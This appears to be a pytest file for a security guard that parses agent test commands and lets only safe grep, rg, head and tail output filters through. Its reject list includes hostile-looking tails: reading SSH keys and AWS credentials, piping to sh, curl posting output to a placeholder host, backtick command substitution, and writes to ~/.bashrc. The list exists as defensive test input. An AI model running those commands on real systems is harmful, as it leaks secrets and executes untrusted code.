from __future__ import annotations

import base64
import io
import json
import sys
from collections.abc import Callable
from pathlib import Path
from types import SimpleNamespace

import pytest

from codex_plugin_scanner.guard import native_runtime
from codex_plugin_scanner.guard.mdm import runtime_request
from codex_plugin_scanner.guard.runtime import contained_output_filters as filters
from codex_plugin_scanner.guard.runtime.contained_wrapper import (
    OutputFilter,
    bounded_output,
    peel_contained_wrapper,
)

_RUNNER = "./node_modules/.bin/vitest run"


@pytest.fixture(autouse=True)
def _peel_from_the_resident(native_contained_wrapper_runtime: Path) -> None:
    """Every peel here is the classifier's answer, asked of the session resident."""


@pytest.mark.parametrize(
    ("command", "stages"),
    [
        (f"{_RUNNER} 2>&1 | grep FAIL", (("grep", "FAIL"),)),
        (f"{_RUNNER} 2>&1 | grep -i error", (("grep", "-i", "error"),)),
        (
            f'{_RUNNER} 2>&1 | grep -B 3 "at async createViteServer" | head -8',
            (("grep", "-B", "3", "at async createViteServer"), ("head", "8")),
        ),
        (f'{_RUNNER} 2>&1 | grep -E "FAIL|Error" | head -8', (("grep", "-E", "FAIL|Error"), ("head", "8"))),
        (f"{_RUNNER} 2>&1 | egrep 'FAIL|Error'", (("egrep", "FAIL|Error"),)),
        (f"{_RUNNER} 2>&1 | tail -5 | head -n 2", (("tail", "5"), ("head", "2"))),
        (
            f"{_RUNNER} 2>&1 | grep -e FAIL -e Error -A2 -m 5",
            (("grep", "-e", "FAIL", "-e", "Error", "-A2", "-m", "5"),),
        ),
        (
            f"{_RUNNER} 2>&1 | grep -v ok | grep -c x | head -1",
            (("grep", "-v", "ok"), ("grep", "-c", "x"), ("head", "1")),
        ),
        (
            f'{_RUNNER} 2>&1 | rg -A 12 "FAIL|AssertionError" | head -40',
            (("rg", "-A", "12", "FAIL|AssertionError"), ("head", "40")),
        ),
        (f"{_RUNNER} 2>&1 | rg -n FAIL", (("rg", "-n", "FAIL"),)),
        (f"{_RUNNER} 2>&1 | rg -B2 -A6 -i error", (("rg", "-B2", "-A6", "-i", "error"),)),
        (f"{_RUNNER} 2>&1 | rg -NU -e FAIL -e Error", (("rg", "-NU", "-e", "FAIL", "-e", "Error"),)),
        (f"{_RUNNER} 2>&1 | rg -v ok | tail -3", (("rg", "-v", "ok"), ("tail", "3"))),
        (f"{_RUNNER} 2>&1 | grep x | sort", (("grep", "x"), ("sort",))),
        (f"{_RUNNER} 2>&1 | sort -u | wc -l", (("sort", "-u"), ("wc", "-l"))),
        (f"{_RUNNER} 2>&1 | head -c 1500", (("head", "-c", "1500"),)),
        (f"{_RUNNER} 2>&1 | tail -c 2000", (("tail", "-c", "2000"),)),
        (
            f'{_RUNNER} 2>&1 | grep -o "CITE_HTML.*" | head -c 1500',
            (("grep", "-o", "CITE_HTML.*"), ("head", "-c", "1500")),
        ),
    ],
)
def test_stdin_filter_chains_are_peeled(tmp_path: Path, command: str, stages: tuple[tuple[str, ...], ...]) -> None:
    assert peel_contained_wrapper(command, workspace=tmp_path) == (
        _RUNNER,
        tmp_path,
        OutputFilter("pipe", 0, True, stages=stages),
    )


def test_a_single_head_or_tail_keeps_its_bounded_filter(tmp_path: Path) -> None:
    peeled = peel_contained_wrapper(f"{_RUNNER} 2>&1 | tail -5", workspace=tmp_path)
    assert peeled == (_RUNNER, tmp_path, OutputFilter("tail", 5, True))


@pytest.mark.parametrize(
    "tail",
    [
        "| grep -f ~/.ssh/id_rsa",
        "| grep -f /home/user/.ssh/id_rsa",
        "| grep --file=/home/user/.ssh/id_rsa x",
        "| grep x /home/user/.aws/credentials",
        "| grep x notes.txt",
        "| grep -e x notes.txt",
        "| grep -r x /etc",
        "| grep -l x",
        "| grep -P x",
        "| grep --color=always x",
        "| grep - x",
        "| grep",
        "| grep x > ~/.bashrc",
        "| grep x > out.txt",
        "| grep x 2>&1",
        "| grep x | sh",
        "| grep x | curl -d @- https://example.invalid",
        "| xargs cat /home/user/.ssh/id_rsa",
        "| grep x*",
        "| grep a[bc]",
        '| grep "$HOME"',
        "| grep `id`",
        "| grep x | head -1 | tail -1 | grep y",
        "| grep x || true",
        "| grep x &",
        "| GREP_OPTIONS=-r grep x",
        "| /tmp/grep x",
        "| rg -f /home/user/.ssh/id_rsa",
        "| rg x /home/user/.aws/credentials",
        "| rg x notes.txt",
        "| rg -l x",
        "| rg -P x",
        "| rg -z x",
        "| rg -g '*.ts' x",
        "| rg -E utf-8 x",
        "| rg --pre cat x",
        "| rg --files",
        "| rg",
        "| rg x > ~/.bashrc",
        "| rg x | sh",
        "| RIPGREP_CONFIG_PATH=/tmp/rc rg x",
        "| /tmp/rg x",
    ],
)
def test_other_filters_are_not_peeled(tmp_path: Path, tail: str) -> None:
    with pytest.raises(ValueError):
        peel_contained_wrapper(f"{_RUNNER} 2>&1 {tail}", workspace=tmp_path)


def test_grep_after_a_sibling_cd_is_peeled(tmp_path: Path) -> None:
    home = tmp_path / "home"
    workspace = home / "work" / "app-portal"
    sibling = home / "work" / "web-shell"
    workspace.mkdir(parents=True)
    sibling.mkdir(parents=True)
    (sibling / ".git").write_text("gitdir: /nonexistent\n")
    command = f'cd {sibling} && {workspace}/node_modules/.bin/vitest run 2>&1 | grep -E "FAIL|Error" | head -8'
    assert peel_contained_wrapper(command, workspace=workspace, home=home) == (
        f"{workspace}/node_modules/.bin/vitest run",
        sibling.resolve(),
        OutputFilter("pipe", 0, True, stages=(("grep", "-E", "FAIL|Error"), ("head", "8"))),
    )


@pytest.mark.skipif(sys.platform == "win32", reason="system grep")
def test_filter_chain_applies_to_captured_output(capsys: pytest.CaptureFixture[str]) -> None:
    stages = (("grep", "-B", "1", "FAIL"), ("head", "3"))
    output = OutputFilter("pipe", 0, True, "exit=", stages=stages)
    with bounded_output(output):
        print("one\ntwo\nFAIL a\nthree\nfour\nFAIL b")
        print("err", file=sys.stderr)
    assert capsys.readouterr().out == "two\nFAIL a\n--\n"
    assert output.status_line(1) == "exit=0\n"

    missing = OutputFilter("pipe", 0, False, "exit=", stages=(("fgrep", "a.b"),))
    with bounded_output(missing):
        print("axb")
    assert capsys.readouterr().out == ""
    assert missing.status_line(0) == "exit=1\n"


def test_byte_bounds_cut_the_captured_output(capsys: pytest.CaptureFixture[str]) -> None:
    head = OutputFilter("pipe", 0, True, stages=(("head", "-c", "6"),))
    with bounded_output(head):
        print("one\ntwo\nthree")
    assert capsys.readouterr().out == "one\ntw"

    tail = OutputFilter("pipe", 0, True, stages=(("tail", "-c", "6"),))
    with bounded_output(tail):
        print("one\ntwo\nthree")
    assert capsys.readouterr().out == "three\n"


def test_a_byte_bound_cuts_where_the_program_would() -> None:
    """A cut inside a character keeps the bytes `head -c` would have printed."""
    assert filters.keep_bytes("héllo", "head", 2) == "h\udcc3"
    assert filters.keep_bytes("héllo", "head", 3) == "hé"
    assert filters.keep_bytes("héllo", "tail", 3) == "llo"
    assert filters.keep_bytes("héllo", "tail", 0) == ""


def test_a_bound_larger_than_the_output_keeps_all_of_it() -> None:
    """`head`/`tail` asked for more than there is print everything, as the programs do."""
    assert filters.keep_bytes("abc", "tail", 5) == "abc"
    assert filters.keep_bytes("abc", "head", 5) == "abc"
    assert filters.keep_lines(["one\n", "two\n"], "tail", 3) == ["one\n", "two\n"]


def test_a_partial_character_reaches_a_strict_stdout(monkeypatch: pytest.MonkeyPatch) -> None:
    """A cut inside a character writes its bytes rather than raising on the sink."""
    stream = io.TextIOWrapper(io.BytesIO(), encoding="utf-8", errors="strict", write_through=True)
    monkeypatch.setattr(sys, "stdout", stream)
    head = OutputFilter("pipe", 0, True, stages=(("head", "-c", "2"),))
    with bounded_output(head):
        print("héllo", end="")
    assert stream.buffer.getvalue() == b"h\xc3"


def test_a_line_bound_keeps_the_streams_own_encoding(monkeypatch: pytest.MonkeyPatch) -> None:
    """`head -N` cuts between characters, so its text goes out as the stream encodes it."""
    stream = io.TextIOWrapper(io.BytesIO(), encoding="latin-1", errors="strict", write_through=True)
    monkeypatch.setattr(sys, "stdout", stream)
    head = OutputFilter("head", 1, True)
    with bounded_output(head):
        print("héllo")
    assert stream.buffer.getvalue() == "héllo\n".encode("latin-1")


def test_a_line_only_chain_keeps_the_streams_own_encoding(monkeypatch: pytest.MonkeyPatch) -> None:
    """A chain that cuts only by lines emits the bytes the stream encodes, not UTF-8."""
    stream = io.TextIOWrapper(io.BytesIO(), encoding="latin-1", errors="strict", write_through=True)
    monkeypatch.setattr(sys, "stdout", stream)
    chain = OutputFilter("pipe", 0, True, stages=(("tail", "2"), ("head", "1")))
    with bounded_output(chain):
        print("first")
        print("héllo")
        print("last")
    assert stream.buffer.getvalue() == "héllo\n".encode("latin-1")


def _answer_with(
    monkeypatch: pytest.MonkeyPatch, answer: dict[str, object] | None, *, offered: bool = True
) -> list[dict[str, object]]:
    sent: list[dict[str, object]] = []

    def _runtime_answer(
        _feature: str, _command: str, request: Callable[[], dict[str, object]], **_options: object
    ) -> object:
        if _feature == filters._CHAIN_FEATURE or not offered:
            return None
        sent.append(request())
        return answer

    monkeypatch.setattr(runtime_request, "runtime_answer", _runtime_answer)
    return sent


def test_a_matcher_prints_back_the_pipeline_bytes(monkeypatch: pytest.MonkeyPatch) -> None:
    """A matcher fed a partial character returns its bytes, not a replacement one."""
    sent = _answer_with(monkeypatch, {"stdout": base64.b64encode(b"h\xc3\n").decode(), "stderr": "", "status": 0})
    text, _diagnostics, status = filters.apply_filters("héllo\n", (("head", "-c", "2"), ("grep", "h")))
    assert text == "h\udcc3\n"
    assert status == 0
    assert sent == [
        {"schema": "contained-output-match.v1", "program": "grep", "arguments": ["h"], "input": "aMM="},
    ]


def test_an_rg_stage_filters_captured_output(capsys: pytest.CaptureFixture[str]) -> None:
    output = OutputFilter("pipe", 0, True, "exit=", stages=(("rg", "-A", "1", "FAIL"), ("head", "2")))
    with bounded_output(output):
        print("one\nFAIL a\ntwo\nthree")
    captured = capsys.readouterr()
    if "rg: not found" in captured.err:
        pytest.skip("ripgrep not installed")
    assert captured.out == "FAIL a\ntwo\n"
    assert output.status_line(1) == "exit=0\n"


def test_a_missing_runtime_reports_the_status_a_shell_gives(monkeypatch: pytest.MonkeyPatch) -> None:
    sent = _answer_with(monkeypatch, None, offered=False)
    text, diagnostics, status = filters.apply_filters("x\n", (("rg", "x"),))
    assert (text, status) == ("", 127)
    assert "rg: native runtime unavailable" in diagnostics
    assert sent == []


def test_a_runtime_that_fails_after_offering_the_matcher_is_not_missing(monkeypatch: pytest.MonkeyPatch) -> None:
    """A runtime that ran and gave no answer (a timeout, an oversized answer) exits 2, not 127."""
    sent = _answer_with(monkeypatch, None)
    text, diagnostics, status = filters.apply_filters("x\n", (("grep", "x"),))
    assert (text, status) == ("", 2)
    assert "did not finish" in diagnostics
    assert len(sent) == 1


def test_a_capture_too_large_for_the_runtime_is_refused_before_sending(monkeypatch: pytest.MonkeyPatch) -> None:
    sent = _answer_with(monkeypatch, {"stdout": "", "stderr": "", "status": 0})
    monkeypatch.setattr(filters, "_MATCH_INPUT_LIMIT", 4)
    text, diagnostics, status = filters.apply_filters("hello\n", (("grep", "h"),))
    assert (text, status) == ("", 2)
    assert "too large to filter" in diagnostics
    assert sent == []


def test_a_matcher_the_runtime_could_not_finish_prints_nothing(monkeypatch: pytest.MonkeyPatch) -> None:
    _ = _answer_with(monkeypatch, {"error": "contained_output_filter_failed"})
    text, diagnostics, status = filters.apply_filters("x\n", (("grep", "x"),))
    assert (text, status) == ("", 2)
    assert "did not finish" in diagnostics


@pytest.mark.parametrize(
    ("text", "stages"),
    [
        ("one\r\ntwo\x85three\u2028four\u2029last", (("tail", "3"), ("head", "2"), ("cat",))),
        ("α\udc80\nβ\udcff\r\n", (("head", "-c", "3"), ("tail", "-c", "2"), ("cat",))),
        ("fixture one\nignored\nfixture two\n", (("tail", "3"), ("grep", "fixture"), ("head", "1"))),
        ("not matched\n", (("grep", "fixture"), ("head", "1"))),
    ],
)
def test_complete_native_chain_matches_compatibility(
    monkeypatch: pytest.MonkeyPatch, text: str, stages: tuple[filters.Stage, ...]
) -> None:
    expected = filters._apply_filters_compat(text, stages)

    def forbidden(*_args: object) -> tuple[str, str, int]:
        pytest.fail("Selected native chain ran the Python compatibility implementation")

    monkeypatch.setattr(filters, "_apply_filters_compat", forbidden)
    assert filters.apply_filters(text, stages) == expected


def test_selected_chain_failure_never_retries(monkeypatch: pytest.MonkeyPatch) -> None:
    def selected(feature: str, command: str, request: Callable[[], dict[str, object]], **_kwargs: object) -> None:
        assert feature == filters._CHAIN_FEATURE
        assert command == filters._MATCH_COMMAND
        assert request()["schema"] == filters._CHAIN_SCHEMA

    def forbidden(*_args: object) -> tuple[str, str, int]:
        pytest.fail("Selected native chain failure retried compatibility")

    monkeypatch.setattr(runtime_request, "runtime_answer", selected)
    monkeypatch.setattr(filters, "_apply_filters_compat", forbidden)
    stages = (("grep", "fixture"), ("head", "1"))
    assert filters.apply_filters("one\ntwo\n", stages) == (
        "",
        "hol-guard: the output filter chain did not finish\n",
        2,
    )


def test_unavailable_chain_retains_compatibility(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(runtime_request, "runtime_answer", lambda *_args, **_kwargs: None)
    assert filters.apply_filters("one\ntwo\n", (("grep", "one"), ("head", "1"))) == (
        "",
        "hol-guard: grep: native runtime unavailable\n",
        0,
    )


def test_pure_bounds_do_not_depend_on_native_runtime(monkeypatch: pytest.MonkeyPatch) -> None:
    def forbidden(*_args: object, **_kwargs: object) -> None:
        pytest.fail("Pure output bounds attempted to select native runtime")

    monkeypatch.setattr(runtime_request, "runtime_answer", forbidden)
    assert filters.apply_filters("one\ntwo\n", (("tail", "1"),)) == ("two\n", "", 0)
    assert filters.apply_filters("one\ntwo\n", (("head", "2"), ("tail", "1"))) == ("two\n", "", 0)


def test_large_or_multi_matcher_chain_preselects_compatibility(monkeypatch: pytest.MonkeyPatch) -> None:
    def forbidden(*_args: object, **_kwargs: object) -> None:
        pytest.fail("An unsupported chain selected native execution")

    monkeypatch.setattr(runtime_request, "runtime_answer", forbidden)
    monkeypatch.setattr(filters, "_MATCH_INPUT_LIMIT", 4)
    assert filters.apply_filters("one\ntwo\n", (("head", "1"),)) == ("one\n", "", 0)
    observed: list[tuple[filters.Stage, ...]] = []

    def compatibility(text: str, stages: tuple[filters.Stage, ...]) -> tuple[str, str, int]:
        observed.append(stages)
        return text, "", 0

    monkeypatch.setattr(filters, "_apply_filters_compat", compatibility)
    multi = (("grep", "a"), ("sort",))
    assert filters.apply_filters("a\n", multi) == ("a\n", "", 0)
    assert observed == [multi]


def test_recombining_surrogateescaped_bytes_preselect_compatibility(monkeypatch: pytest.MonkeyPatch) -> None:
    def forbidden(*_args: object, **_kwargs: object) -> None:
        pytest.fail("Non-roundtripping text selected byte-native execution")

    monkeypatch.setattr(runtime_request, "runtime_answer", forbidden)
    # Separate surrogateescaped bytes can be a real Unicode line ending once
    # encoded together. Python's original string has no such line ending.
    text = "\udcc2\udc85remaining"
    assert text.encode("utf-8", "surrogateescape").decode("utf-8", "surrogateescape") != text

    def matcher(value: str, stage: filters.Stage) -> tuple[str, str, int]:
        assert stage == ("cat",)
        assert value == text  # No erroneous byte-native line split.
        return value.encode("utf-8", "surrogateescape").decode("utf-8", "surrogateescape"), "", 0

    monkeypatch.setattr(filters, "_match_lines", matcher)
    assert filters.apply_filters(text, (("head", "1"), ("cat",))) == ("\x85remaining", "", 0)


def test_oversize_chain_request_preselects_compatibility(monkeypatch: pytest.MonkeyPatch) -> None:
    # The complete capture plus serialized argument list can exceed the
    # runtime's request cap even when the first head would shrink the input.
    stages = (("head", "1"), ("grep", "fixture"))
    monkeypatch.setattr(filters, "_CHAIN_REQUEST_LIMIT", 800)
    assert not filters._chain_request_fits(40, stages)

    def selected(*_args: object, **_kwargs: object) -> None:
        pytest.fail("An over-budget wire selected native execution")

    observed: list[tuple[filters.Stage, ...]] = []

    def compatibility(text: str, stages: tuple[filters.Stage, ...]) -> tuple[str, str, int]:
        observed.append(stages)
        return text, "", 0

    monkeypatch.setattr(runtime_request, "runtime_answer", selected)
    monkeypatch.setattr(filters, "_apply_filters_compat", compatibility)
    text = "fixture\n" + "x" * 32
    assert filters.apply_filters(text, stages) == (text, "", 0)
    assert observed == [stages]


def test_large_capture_that_head_would_shrink_never_selects_chain(monkeypatch: pytest.MonkeyPatch) -> None:
    def forbidden(*_args: object, **_kwargs: object) -> None:
        pytest.fail("A capture beyond the hook-launch wire cap selected native execution")

    monkeypatch.setattr(runtime_request, "runtime_answer", forbidden)

    def matcher(text: str, stage: filters.Stage) -> tuple[str, str, int]:
        assert stage == ("grep", "fixture")
        assert text == "fixture\n"
        return text, "", 0

    monkeypatch.setattr(filters, "_match_lines", matcher)
    text = "fixture\n" + "x" * (13 * 1024 * 1024)
    assert filters.apply_filters(text, (("head", "1"), ("grep", "fixture"))) == ("fixture\n", "", 0)


def test_launcher_preflight_counts_nested_json_and_frozen_environment(monkeypatch: pytest.MonkeyPatch) -> None:
    # At the same selected path, the nested request fits with short metadata
    # but not once escaped environment text exhausts the outer line cap.
    path = Path("/fixture/hol-guard-runtime")
    command = filters._MATCH_COMMAND
    stages = (("head", "1"), ("grep", "fixture\u2028𐐷"))
    capture = "line" * 20
    request = {
        "schema": filters._CHAIN_SCHEMA,
        "stages": stages,
        "input": base64.b64encode(capture.encode()).decode("ascii"),
    }
    input_text = json.dumps(request, sort_keys=True)
    upper = filters._chain_escaped_input_bound(len(capture), stages)
    assert len(json.dumps(input_text)) - 2 <= upper

    env = {"LC_ALL": "C", "LANG": "fixture-𐐷"}
    path_bound = 12 * (2 * len(str(path)) + len(command) + len("--stdin"))
    env_bound = sum(8 + 12 * (len(k) + len(v)) for k, v in env.items())
    cap = upper + 1024 + path_bound + env_bound
    monkeypatch.setattr(runtime_request, "_LAUNCHER_REQUEST_LIMIT", cap)
    assert runtime_request._launcher_request_fits(path, command, env, upper)
    assert not runtime_request._launcher_request_fits(path, command, {**env, "HOME": "x"}, upper)
    operation = {
        "op": "launch",
        "command": [str(path), command, "--stdin"],
        "input_text": input_text,
        "cwd": str(path.parent),
        "environment": env,
        "output_limit": filters._MATCH_OUTPUT_LIMIT,
        "raw_output": False,
        "parent_liveness": False,
        "allow_breakaway": False,
        "kill_on_close": True,
        "job_memory_limit_bytes": None,
        "active_process_limit": None,
        "timeout_millis": 70_000,
    }
    assert len(json.dumps(operation).encode("utf-8")) <= cap
    status = SimpleNamespace(
        available=True,
        compatible=True,
        identity=SimpleNamespace(path=path),
        capabilities=SimpleNamespace(features=(filters._CHAIN_FEATURE,)),
    )
    monkeypatch.setattr(native_runtime, "native_runtime_status", lambda **_kwargs: status)
    monkeypatch.setattr(native_runtime, "_isolated_environment_with", lambda _keys: env)
    selected: list[object] = []

    def build() -> dict[str, object]:
        selected.append(request)
        return request

    def transport(executable: Path, args: tuple[str, ...], **kwargs: object) -> str:
        assert executable == path and args == (command, "--stdin")
        assert kwargs["isolated_environment_snapshot"] is env
        return '{"stdout":"","stderr":"","status":0}'

    monkeypatch.setattr(native_runtime, "_run_native_process", transport)
    assert runtime_request.runtime_answer(
        filters._CHAIN_FEATURE,
        command,
        build,
        timeout_seconds=70,
        output_limit=filters._MATCH_OUTPUT_LIMIT,
        launcher_escaped_input_upper_bound=upper,
    ) == {"stdout": "", "stderr": "", "status": 0}
    assert selected == [request]
    monkeypatch.setattr(native_runtime, "_isolated_environment_with", lambda _keys: {**env, "HOME": "x"})
    assert (
        runtime_request.runtime_answer(
            filters._CHAIN_FEATURE,
            command,
            build,
            timeout_seconds=70,
            output_limit=filters._MATCH_OUTPUT_LIMIT,
            launcher_escaped_input_upper_bound=upper,
        )
        is None
    )
    assert selected == [request]  # Too large: never call the selecting builder.
